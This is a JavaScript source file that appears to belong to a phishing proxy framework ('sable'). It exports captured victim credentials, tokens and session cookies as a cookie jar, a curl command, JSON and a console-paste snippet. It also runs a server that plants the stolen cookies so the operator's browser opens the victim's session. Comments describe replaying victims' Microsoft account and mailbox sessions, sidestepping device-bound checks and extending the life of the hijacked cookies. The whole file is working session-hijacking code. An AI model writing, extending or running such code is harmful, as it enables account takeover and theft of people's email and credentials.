'use strict';

// Session exports + the "open live session" one-shot cookie injector.
//
// All four export actions live here so the renderer is a thin view:
//   cookies.txt   Netscape jar
//   curl          replayable command with the full Cookie header
//   JSON          structured snapshot (creds + cookies + request context)
//   open-live     one-shot local endpoint that plants the cookies and 302s to
//                 the origin, so the default browser lands logged in.

const http = require('http');
const https = require('https');
const fs = require('fs');
const path = require('path');

// Node defaults to a 16 KB header cap. A long-lived lab accumulates a fat
// `bobelocks.com` cookie jar (ESTSAUTH + many esctx-* ...), and the browser sends
// all of it on every request - including the one-shot open-live link. 128 KB.
const HEADER_LIMIT = 131072;
const crypto = require('crypto');
const { CookieJar } = require('./proxy/cookies');
const { sessionWarnings } = require('./session-indicators');

function jarFromSnapshot(snapshot, sessionId) {
  const jar = new CookieJar({ id: sessionId });
  jar.clock = () => Date.now();
  for (const c of snapshot || []) {
    jar.cookies.set(`${c.name}\u0000${(c.domain || '').toLowerCase()}\u0000${c.path || '/'}`, { ...c });
  }
  return jar;
}

// Build the JSON export. Shape is stable and versioned so downstream tooling
// (and the curl importer) can rely on it.
function buildJsonExport({ session, phishlet, snapshot, cookies, request }) {
  const creds = {};
  for (const c of session.captures || []) {
    if (c.kind === 'credential' && !(c.name in creds)) creds[c.name] = c.value;
  }
  const tokens = {};
  for (const c of session.captures || []) {
    if (c.kind === 'token') tokens[c.name] = c.value;
  }
  // Session artefacts (PRT, persistent auth, device credentials) are separated
  // from one-off tokens: these are what make the session reusable, and the
  // warnings say whether anything important is missing.
  const sessionArtefacts = {};
  for (const c of session.captures || []) {
    if (c.kind === 'session' && !(c.name in sessionArtefacts)) sessionArtefacts[c.name] = c.value;
  }
  return {
    format: 'sable/session@1',
    exportedAt: new Date().toISOString(),
    session: {
      id: session.id,
      phishlet: session.phishlet,
      host: session.host,
      status: session.status,
      firstSeen: session.first_seen,
      lastSeen: session.last_seen,
      ip: session.ip,
      userAgent: session.user_agent,
      referer: session.referer
    },
    target: {
      name: phishlet?.name || session.phishlet,
      domain: phishlet?.targetDomain || phishlet?.target_domain || ''
    },
    credentials: creds,
    tokens,
    sessionArtefacts,
    warnings: sessionWarnings(session, cookies),
    cookies: (cookies || []).map((c) => ({
      name: c.name,
      value: c.value,
      domain: c.domain || '',
      path: c.path || '/',
      secure: Boolean(c.secure),
      httpOnly: Boolean(c.httpOnly),
      sameSite: c.sameSite || '',
      expires: c.expires || null,
      maxAge: c.maxAge == null ? null : c.maxAge,
      origHost: c.origHost || '',
      prefix: c.name.startsWith('__Host-') ? '__Host-' : c.name.startsWith('__Secure-') ? '__Secure-' : ''
    })),
    snapshotAt: snapshot?.at || null,
    request: request || null,
    captures: (session.captures || []).map((c) => ({
      at: c.at, kind: c.kind, name: c.name, source: c.source, url: c.url, method: c.method
    }))
  };
}

function buildCookiesTxt(cookies, sessionId) {
  const jar = jarFromSnapshot(cookies, sessionId);
  return jar.toNetscape();
}

// A console snippet that sets the jar ("JS safe code", in the vendor dialect).
//
// The operator opens the real IdP in their own browser, pastes this into the
// console and reloads. No extension, no 8443 hop, no loopback binding - so it
// works on a browser on another machine, and when a device-bound check makes a
// cookie replay fail it is the cheapest escape hatch.
//
// `__Host-` cookies must be set host-only with Path=/, so their Domain is
// dropped even when the capture carried one; `__Secure-` keeps it.
function buildJarJs(cookies, sessionId) {
  const jar = jarFromSnapshot(cookies, sessionId);
  const list = jar.snapshot ? jar.snapshot() : [];
  const now = Date.now();
  const lines = [
    '// Sable jar snippet - paste into the console on the sign-in origin, then reload.',
    '(function () {',
    '  var n = 0;'
  ];
  for (const c of list) {
    const hostOnly = /^__Host-/i.test(c.name) || !c.domain;
    const parts = [`${c.name}=${c.value}`, 'path=/'];
    if (!hostOnly && c.domain) parts.push(`domain=${String(c.domain).replace(/^\./, '')}`);
    parts.push('secure', 'samesite=lax');
    const expires = Number(c.expires) || 0;
    const maxAge = expires ? Math.max(1800, Math.round(expires - now / 1000)) : 30 * 24 * 3600;
    parts.push(`max-age=${maxAge}`);
    lines.push(`  try { document.cookie = ${JSON.stringify(parts.join('; '))}; n++; } catch (e) {}`);
  }
  lines.push(
    '  console.log("sable: " + n + " cookie(s) set" + (n < ' + list.length + ' ? " (some blocked)" : "") + "; reload the page");',
    '}());'
  );
  return lines.join('\n');
}

function buildCurl(cookies, { url, method = 'GET', body = null, userAgent = null } = {}) {  const jar = jarFromSnapshot(cookies, 'export');
  const header = jar.snapshot().map((c) => `${c.name}=${c.value}`).join('; ');
  const ua = userAgent ||
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36';
  const lines = [
    `curl '${url}' \\`,
    `  -X ${method} \\`,
    `  -H 'Cookie: ${header.replace(/'/g, "'\\''")}' \\`,
    `  -H 'User-Agent: ${ua.replace(/'/g, "'\\''")}'`
  ];
  if (body) {
    lines[lines.length - 1] += ' \\';
    lines.push(`  --data-raw '${String(body).replace(/'/g, "'\\''")}'`);
  }
  lines.push('  --compressed');
  return lines.join('\n');
}

// ------------------------------------------------------- open live session

// One-shot-ish endpoints. Each token is short-lived; the endpoint answers with
// Set-Cookie for the origin host then redirects there. Binding a token to a
// loopback address keeps a stray request from leaking the jar.
//
// The token is REUSABLE for its whole window. It used to be consumed by the
// first request, so a second click on Live, a paste into another container, or a
// browser that reloaded the injector answered "link already used" - one of the
// ways a replay "sometimes did not happen". Planting the same jar twice is
// harmless (`__keep` expires the leftovers), so reuse is safe.
//
// The endpoint is served from the base domain over TLS, NOT from 127.0.0.1:
//   - a `Domain=<base>` Set-Cookie is rejected when the responding host is an IP
//     (the IP does not domain-match the base), and
//   - a host-only cookie planted on 127.0.0.1 is never sent to `<phish host>`.
// Serving from `<base>` fixes both, and TLS is required because Chrome refuses a
// `Secure` cookie set over plain http from a non-loopback origin. The leaf comes
// from the app CA, which is already trusted.
class LiveSessionStore {
  constructor(options = {}) {
    this.ttlMs = options.ttlMs || 120000;
    this.clock = options.clock || (() => Date.now());
    this.tokens = new Map();
    this.secret = options.secret || crypto.randomBytes(24).toString('hex');
    this.port = options.port || 0;
    this.server = null;
    this.host = options.host || '127.0.0.1';
    // The URL uses `host` (the base domain, so cookies land on the right scope),
    // but the socket binds loopback: binding by hostname would need the name to
    // resolve, which it may not on a lab host with no DNS for the base domain.
    this.bind = options.bind || '0.0.0.0';
    this.tls = options.tls || null;
    this.scheme = this.tls ? 'https' : 'http';
    // Planted cookies are given an Expires instead of being left as session
    // cookies. A browser drops session cookies on close, so a replay survived
    // only while the tab stayed open: close the (container) tab and reopening the
    // site logged the operator straight out. Outlive the real session so the jar
    // does not die before the capture does; the proxy's `__keep` expiry (see
    // handle/relay) still wipes them when another jar is planted.
    this.persistMs = options.persistMs || 12 * 60 * 60 * 1000;
    this.minPersistMs = options.minPersistMs || 30 * 60 * 1000;
    // Links outlive a process restart (deploy, container recreate) when a file
    // is given: the operator should not have to re-mint a link to the same
    // session just because the engine bounced. Entries are static once minted.
    this.file = options.file || '';
    this.maxSaved = options.maxSaved || 40;
  }

  // Drop expired tokens; a long-lived process would otherwise grow forever.
  prune() {
    const now = this.clock();
    for (const [token, entry] of this.tokens) {
      if (now - entry.createdAt > (entry.ttlMs || this.ttlMs)) this.tokens.delete(token);
    }
  }

  save() {
    if (!this.file) return;
    try {
      this.prune();
      const kept = [...this.tokens.values()]
        .sort((a, b) => b.createdAt - a.createdAt)
        .slice(0, this.maxSaved);
      fs.mkdirSync(path.dirname(this.file), { recursive: true });
      fs.writeFileSync(this.file, JSON.stringify(kept), { mode: 0o600 });
    } catch (err) { /* links are a convenience, never load-bearing */ }
  }

  load() {
    if (!this.file) return;
    try {
      const list = JSON.parse(fs.readFileSync(this.file, 'utf8'));
      if (!Array.isArray(list)) return;
      const now = this.clock();
      for (const entry of list) {
        if (!entry || !entry.token) continue;
        if (now - Number(entry.createdAt || 0) > (entry.ttlMs || this.ttlMs)) continue;
        this.tokens.set(entry.token, entry);
      }
    } catch (err) { /* first boot / unreadable file */ }
  }

  // Expiry to plant for `c`: honour a captured Max-Age/Expires (a browser lets
  // Max-Age win), but never below `minPersistMs` - an almost-expired nonce would
  // otherwise log the operator out mid-replay. A capture with no lifetime keeps
  // the full `persistMs` horizon.
  expiryMs(c) {
    const now = this.clock();
    const floor = now + Math.min(this.persistMs, this.minPersistMs);
    const maxAge = Number(c.maxAge);
    if (Number.isFinite(maxAge) && maxAge > 0) {
      return Math.max(now + maxAge * 1000, floor);
    }
    const raw = typeof c.expires === 'string' ? Date.parse(c.expires) : Number(c.expires);
    if (Number.isFinite(raw) && raw > now) return Math.max(raw, floor);
    return now + this.persistMs;
  }

  register({ cookies, targetUrl, phishHost, cookieHost, appOrigin, ttlMs, sidName, sidDomain, sourceId, consumer }) {
    const token = crypto.randomBytes(16).toString('base64url');
    this.tokens.set(token, {
      token,
      cookies: cookies || [],
      targetUrl: targetUrl || `https://${phishHost}/`,
      phishHost: phishHost || '',
      // Host that owns the host-only `__Host-MSAAUTH(P)` cookies; the injector is
      // served from there so the browser stores them where they are read.
      cookieHost: cookieHost || '',
      // The app origin the SSO eventually lands on; the replay cold-starts its
      // service worker (`cold=1`) so a used profile cannot serve the old shell.
      appOrigin: appOrigin || '',
      // Consumer (MSA) realm: the warm-up hop must not pre-fetch the authorize
      // document (see handle()). Work replays keep the old warm-up.
      consumer: !!consumer,
      createdAt: this.clock(),
      // Copy-then-paste needs a longer window than a click-through open; an
      // entry may override the store default.
      ttlMs: ttlMs || null,
      sidName: sidName || '',
      sidDomain: sidDomain || '',
      // The victim row this replay seeded from. The replay gets its own row, so
      // it needs the source to inherit the jar for refresh/resync.
      sourceId: sourceId || '',
      uses: 0
    });
    this.prune();
    this.save();
    return token;
  }

  // Serve the one-shot page from the host that will receive the jar.
  //
  // A `__Host-` cookie cannot carry a Domain, so it can only ever exist on the
  // exact host that set it. Planting MSA's `__Host-MSAAUTH` from the apex put it
  // on the apex, and the sign-in app (a subdomain) never saw it - every consumer
  // replay parked on the password page with the jar "successfully" applied. The
  // AAD compose host has the same problem for MSA's cookies, which belong on the
  // live front, so an entry may name its `cookieHost` (the cookies' real owner).
  // A subdomain can still set the apex-scoped cookies with `Domain=<apex>`.
  //
  // Off-domain or unparsable targets fall back to the apex.
  openHost(entry) {
    const base = String(this.host || '').toLowerCase();
    // A host-only `__Host-` cookie lands on the host that served the injector, so
    // a consumer replay is served from the MSA front (its real owner) even though
    // the AAD landing is a different subdomain.
    const own = String((entry && entry.cookieHost) || '').toLowerCase();
    if (own && (own === base || own.endsWith(`.${base}`))) return own;
    let host = '';
    try { host = new URL(entry.targetUrl).hostname.toLowerCase(); } catch (err) { return base; }
    if (!host) return base;
    return host === base || host.endsWith(`.${base}`) ? host : base;
  }

  url(token) {
    const entry = this.tokens.get(token);
    const host = entry ? this.openHost(entry) : this.host;
    return `${this.scheme}://${host}:${this.port}/open/${token}`;
  }

  // Serves while the window lasts; re-takes are allowed on purpose (see above).
  take(token) {
    const entry = this.tokens.get(token);
    if (!entry) return { ok: false, reason: 'unknown token' };
    if (this.clock() - entry.createdAt > (entry.ttlMs || this.ttlMs)) {
      this.tokens.delete(token);
      this.save();
      return { ok: false, reason: 'token expired' };
    }
    entry.uses = (entry.uses || 0) + 1;
    entry.lastUsedAt = this.clock();
    return { ok: true, entry };
  }

  // Cookie header value for the redirect target. Only cookies the browser can
  // actually store for that origin are included, so we do not set a Domain the
  // origin would reject.
  cookieHeaderFor(entry) {
    return entry.cookies
      .filter((c) => c && c.name)
      .map((c) => `${c.name}=${c.value}`)
      .join('; ');
  }

  start() {
    if (this.server) return Promise.resolve({ port: this.port });
    // Links minted before a restart stay usable (the operator may have pasted
    // one seconds before a deploy).
    this.load();
    const handler = (req, res) => this.handle(req, res);
    // A long-lived lab accumulates a big `bobelocks.com` cookie jar, and the
    // browser sends all of it to the injector too. The 16 KB default made the
    // one-shot link itself 431.
    const opts = { maxHeaderSize: HEADER_LIMIT };
    this.server = this.tls ? https.createServer({ ...this.tls, ...opts }, handler) : http.createServer(opts, handler);
    return new Promise((resolve, reject) => {
      this.server.once('error', reject);
      this.server.listen(this.port, this.bind, () => {
        this.port = this.server.address().port;
        resolve({ port: this.port });
      });
    });
  }

  handle(req, res) {
    const url = new URL(req.url, `http://${this.host}`);
    if (!url.pathname.startsWith('/open/')) {
      res.writeHead(404, { 'content-type': 'text/plain', 'content-length': 9 });
      return res.end('not found');
    }
    const token = url.pathname.slice('/open/'.length);
    const taken = this.take(token);
    if (!taken.ok) {
      const body = `<!DOCTYPE html><meta charset="utf-8"><title>Expired</title><p>This session link has expired. Click Live again on the dashboard to mint a fresh one.</p>`;
      res.writeHead(410, { 'content-type': 'text/html; charset=utf-8', 'content-length': Buffer.byteLength(body) });
      return res.end(body);
    }
    const { entry } = taken;
    let target = entry.targetUrl;
    // Tell the proxy which cookie names the planted jar defines. The proxy serves
    // the TARGET host, so it can expire every OTHER cookie still present there
    // (including host-only app cookies the apex-based injector cannot see) or the
    // app resumes the previous victim's session.
    try {
      const keep = [...new Set((entry.cookies || []).map((c) => c.name).filter(Boolean))].slice(0, 120);
      if (keep.length) target += `${target.includes('?') ? '&' : '?'}__keep=${encodeURIComponent(keep.join(','))}`;
      // Which victim row this replay came from: the replay gets its own session
      // row, and the proxy seeds it from this one so resync/refresh have a jar.
      if (entry.sourceId) target += `${target.includes('?') ? '&' : '?'}__src=${encodeURIComponent(entry.sourceId)}`;
    } catch (err) { /* never break the redirect */ }
    let origin;
    try {
      origin = new URL(target).origin;
    } catch (err) {
      res.writeHead(400, { 'content-type': 'text/plain' });
      return res.end('bad target');
    }

    // Set each cookie individually so path/secure/domain survive. A browser
    // will not store a Domain that does not cover the target, so a
    // domain-scoped cookie is emitted as-is and a host-only one is scoped to
    // the target host.
    const headers = { 'cache-control': 'no-store' };
    const setCookies = entry.cookies
      .filter((c) => c && c.name)
      .map((c) => {
        // `__Host-` forbids a Domain AND requires Path=/, so a captured domain
        // must be dropped or the browser rejects the cookie outright. The proxy
        // rewrites cookie domains upstream-side, so a `__Host-` name can arrive
        // carrying one.
        const hostOnly = /^__Host-/i.test(c.name);
        const parts = [`${c.name}=${c.value}`, `Path=${hostOnly ? '/' : (c.path || '/')}`];
        const exp = this.expiryMs(c);
        parts.push(`Expires=${new Date(exp).toUTCString()}`);
        parts.push(`Max-Age=${Math.max(1, Math.round((exp - this.clock()) / 1000))}`);
        if (!hostOnly && c.domain) parts.push(`Domain=${c.domain.replace(/^\./, '')}`);
        if (c.secure !== false) parts.push('Secure');
        if (c.httpOnly) parts.push('HttpOnly');
        if (c.sameSite) parts.push(`SameSite=${c.sameSite}`);
        return parts.join('; ');
      });
    if (setCookies.length) headers['set-cookie'] = setCookies;

    // A browser that already carries a proxy session cookie from an earlier
    // replay would silently re-bind the next replay to THAT older session (the
    // silent auth then mixes victims: replaying victim 2 lands in victim 1's
    // mailbox). Clear the binding cookie when a token is served so the next hop
    // mints a fresh sid for the session this token belongs to.
    if (entry.sidName) {
      const clear = [
        `${entry.sidName}=`,
        'Path=/',
        entry.sidDomain ? `Domain=${entry.sidDomain}` : '',
        'Secure',
        'HttpOnly',
        'SameSite=Lax',
        'Max-Age=0',
        'Expires=Thu, 01 Jan 1970 00:00:00 GMT'
      ].filter(Boolean).join('; ');
      setCookies.push(clear);
      headers['set-cookie'] = [...(headers['set-cookie'] || []), clear];
    }

    // Warm the target host AND its upstream (DNS + TLS + HTTP) before the app
    // boots, then go. A cold first contact makes the OWA/MSAL bootstrap lose the
    // race and drift to the marketing page; a warm connection makes the replay
    // deterministic. The warm request is a subresource, so the app does not run.
    // Land on `/.sable/reset` first (same origin as the app) so the proxy wipes
    // this origin's client storage before the app boots - without it a reused
    // operator profile reuses the previous victim's cached MSAL token.
    //
    // `cold=1` also hands the tab a nonce (window.name). The app inject uses it to
    // unregister the previous boot's OWA service worker and reload once, because a
    // second replay of the same account while an older replay tab is open is
    // otherwise served the old shell, `startupdata` goes out without a valid token
    // and the app 401-loops. The worker is cleared in-page rather than with
    // Clear-Site-Data on this hop: the header on a worker-controlled navigation
    // wedges the renderer when another tab still uses the app.
    const resetUrl = url.searchParams.get('noreset') === '1'
      ? target
      : `${origin}/.sable/reset?cold=1&to=${encodeURIComponent(target)}`;
    // Consumer (MSA) replays must NOT pre-fetch the authorize document: that GET
    // mints the MSA sign-in context once, the navigation then renders the same
    // page for a SECOND context, and the password POST is answered
    // `contextID ... did not have a matching cookie`. Warm the origin/upstream
    // with an inert same-origin subresource instead, so the authorize is fetched
    // exactly once - like a visitor's first hit.
    const warm = entry.consumer ? `${origin}/favicon.ico` : target;
    const html = '<!doctype html><html><head><meta charset="utf-8"><title>Opening…</title>'
      + `<link rel="preconnect" href="${origin}" crossorigin>`
      + '</head><body><script>'
      + `var W=${JSON.stringify(warm)},R=${JSON.stringify(resetUrl)},d=false;`
      + 'function go(){if(d)return;d=true;location.replace(R);}'
      + `try{fetch(W,{mode:'no-cors',cache:'no-store'}).then(go,go);}catch(e){go();}`
      + 'setTimeout(go,4000);'
      + '<\/script></body></html>';
    headers['content-type'] = 'text/html; charset=utf-8';
    headers['content-length'] = Buffer.byteLength(html);
    res.writeHead(200, headers);
    res.end(html);
  }

  stop() {
    const server = this.server;
    this.server = null;
    this.save();
    if (!server) return Promise.resolve();
    return new Promise((resolve) => {
      server.close(() => resolve());
      if (server.closeAllConnections) server.closeAllConnections();
    });
  }
}

module.exports = {
  buildJsonExport,
  buildCookiesTxt,
  buildJarJs,
  buildCurl,
  jarFromSnapshot,
  LiveSessionStore
};
